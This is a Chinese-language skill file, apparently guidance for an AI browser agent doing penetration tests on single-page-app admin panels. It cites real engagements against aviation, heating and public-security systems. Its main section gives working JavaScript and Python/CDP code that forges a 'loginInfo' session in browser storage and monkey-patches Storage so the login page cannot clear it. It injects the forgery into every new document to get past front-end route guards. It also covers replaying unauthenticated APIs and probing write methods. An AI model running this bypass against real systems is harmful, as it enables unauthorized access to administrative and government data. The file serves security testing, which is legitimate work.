---
name: spa-admin-verification
description: "在浏览器里验证 SPA 后台时用:多模块面板同 DOM 渲染、uid 漂移处置、前端认证检测、路由守卫绕过与假登录态持久化。"
---

# SPA 后台浏览器验证 (SPA Admin Panel Verification)

> 触发: 登录进 SPA 后台后要遍历/验证多模块能力, 或怀疑认证在前端完成时。
> 来源: 2026-08-09 民航绩效系统(<IP>)漏洞链复验 — "未授权泄露→前端认证→后台 8 模块接管" 全链路浏览器实测。


## 何时使用

- 已在浏览器里打开了 SPA 后台,需要**系统性验证**,而不是只截一张图
- 遇到 SPA 专有问题:多模块面板同 DOM 渲染、uid 漂移、路由守卫、假登录态持久化

**不适用**: 还在"有没有后台"的发现阶段时,用 `chrome-hack`。

## 1. 多模块面板 = 同 DOM 渲染 (最大轮次节省点)

SPA 后台点"模块按钮"往往只是切 active 态/滚动, **所有面板的 h3/内容已同时渲染在 DOM**。
逐模块 take_snapshot 会轮次爆炸, 且内容看似"没切换"造成误判。

正确姿势 — 一次 evaluate_script 抓全:
```js
// 全部模块标题
[...document.querySelectorAll('h3')].map(h => h.innerText)
// 某模块内容摘要: 从 h3 向上找父容器
let el = h3; for (let i=0;i<4 && el;i++) el = el.parentElement;
el.innerText.split('\n').filter(t => t.trim() && t.length < 70).slice(0, 15)
```

## 2. uid 漂移处置 (SPA busy/re-render 后必发生)

- 症状: `Element with uid X no longer exists`、快照只剩 `RootWebArea ... busy`。
- 处置: reload → 重新 take_snapshot; 或直接放弃 uid, 用 evaluate_script 文本匹配点击:
```js
[...document.querySelectorAll('button')].find(b => b.innerText.includes('配置参数后台')).click()
```
- **隐藏按钮也能点**: 非激活面板的按钮 `offsetParent === null` (不可见), 但 DOM `.click()`
  依然触发 React onClick — 可编程点击验证, 不要求可见。

## 3. 前端认证检测 (泄露即接管)

登录跳转后 `list_network_requests` (filter resourceTypes=[xhr,fetch]) 若**只有未授权数据接口**
(如 `GET /api/db`)而无独立 auth/login API → 认证在前端本地完成, 凭据全部来自泄露数据。
这是"未授权泄露 → 直接接管"链路的决定性证据, 必须写进报告。
对照: 服务端认证存在时登录必然出现新的 auth 请求 (POST /login 等)。

## 3.5 路由守卫绕过 + 假数据持久化 (2026-08-10 供热平台实测, 用户两次纠正)

SPA 后台未登录被弹回登录页时, 先看守卫实现: Angular/Vue 常只查
`localStorage.loginInfo` 是否存在(无真实性校验)。**伪造即进后台**。

```js
// 伪造 loginInfo (Angular 例: 字段按页面 JSON.parse(localStorage.loginInfo).xxx 反推)
localStorage.setItem("loginInfo", JSON.stringify(
  {userid:1, organizeid:1, departmentid:1, organizetype:0, organizename:"某公司", username:"admin"}));
```

**必须持久化(用户纠正: 假数据不持久 = desjs/新tab 分析的是登录页而非后台页)**:
- localStorage + **sessionStorage 双写**(Angular 可能读其一)
- **monkey-patch 防清空**: 登录页 JS 常执行 `localStorage.loginInfo=''`,
  reload/切路由后假数据被清 → patch `Storage.prototype.setItem/removeItem`,
  `key==='loginInfo' && 空值` 时 return 拦截
- 跨 tab 生效: 同源 localStorage 共享, 新开 tab 直接进后台(无需重新伪造)

**⚠️ runtime monkey-patch 不跨导航 — 文档级注入才是最终解 (供热平台实测, 用户两次纠正)**:
- 坑: Runtime.evaluate 注入的 patch **只在当前文档有效**, `location.href` 跳转/reload 后新文档
  无 patch, 登录页 `localStorage.loginInfo=''` 又执行 → 假数据被清, 所有 tab 弹回登录页
- 正确姿势: CDP **`Page.addScriptToEvaluateOnNewDocument`** — 注入脚本在**每次新文档创建时
  先于页面 JS 执行**: 立即写假 loginInfo(双 storage) + patch setItem/removeItem 拦截清空,
  **跨导航/跨 tab/新开页面全部生效** (<客户域名> gongan 公安版后台即此解锁):
```python
ws.send(json.dumps({"id": 1, "method": "Page.addScriptToEvaluateOnNewDocument", "params": {
    "source": """(function(){
      var fake = JSON.stringify({userid:1, organizeid:1, departmentid:1, organizetype:0,
                                 organizename:"某公司", username:"admin"});
      localStorage.setItem("loginInfo", fake); sessionStorage.setItem("loginInfo", fake);
      var s = Storage.prototype.setItem;
      Storage.prototype.setItem = function(k, v) {
        if (k === "loginInfo" && (!v || v === "" || v === "null")) return;  // 拦清空
        return s.call(this, k, v);
      };
      var r = Storage.prototype.removeItem;
      Storage.prototype.removeItem = function(k) { if (k === "loginInfo") return; return r.call(this, k); };
    })()"""}}))
# 之后 Page.navigate 到目标, 每次加载自带假登录态; 新开 tab(/json/new)同源共享照样进后台
```
- 进后台后再导航**兄弟后台目录**(如 /gongan/app.html 公安版) — 同源 loginInfo 直接放行,
  **别从 HTTP 直测裸页面**(会弹回登录框); 弹回 = 该路由有硬校验(后端 session), 记录差异

**绕过后保持后台状态**(用户纠正: 进后台≠切走):
- 停留后台页让 Angular 自动发 $http(真实参数) → 页面自动渲染业务数据,
  比手动盲测 method 精准(controller 自动带 userid/organizeid 等)
- **能进的路由 vs 弹回登录的路由分开记录** — 差异 = 前端可绕 vs 硬校验(后端/额外守卫)
- desjs 历史产出(DESJS_DIR/*_hits.txt)先查 — 可能昨天已扫过目标, 直接消费补漏

## 4. 接口证据采集

- `get_network_request(reqid=N)` 拿单个请求的请求/响应头体: server 指纹 (nginx 版本)、
  CORS 头 (`access-control-allow-origin:*`)、响应 JSON。
- 未授权接口用 urllib 无 Cookie 重放 (同 UA) 独立存证, 并保存原始响应到 evidence/ 目录
  (大 JSON 先落盘再分析: 只打印表名+行数+首行, 严禁全量打印; 下载慢设 30~180s 超时)。
- OPTIONS 探测写接口: 全 204 + CORS 全开 = 服务端无方法限制, 可提示进一步测写接口。

## 5. 无害功能验证 (证明能力但不破坏)

- 用只读导出类操作证明模块能力: 选单个最小范围 (如 1 人) → 导出 Excel → 看 toast
  ("已导出 1 人、31 天...")。不碰 写/删/清空/覆盖 按钮。
- 每个模块记: 面板标题 + 关键按钮/输入 + 验证动作与 toast 输出。

## 6. 复验旧报告如实记录漂移

表数量、密码项、功能点与上次报告不一致时 (如"首席密码已不存在"、19 表→10 表),
明确标注差异, 不硬套旧结论。证据以本次真实 HTTP 状态码/响应片段/浏览器操作记录为准。

## 案例与落库

- `references/<IP>-case.md` — 民航绩效系统完整证据链 + pentrack 待落库结构化条目
  (项目 `50a4e6dd8af3`, asset/vuln/fact/chain 模板可直接照抄执行)。
- 落库纪律见 blackboard-discipline; pentrack 工具用法见 desforhermes。
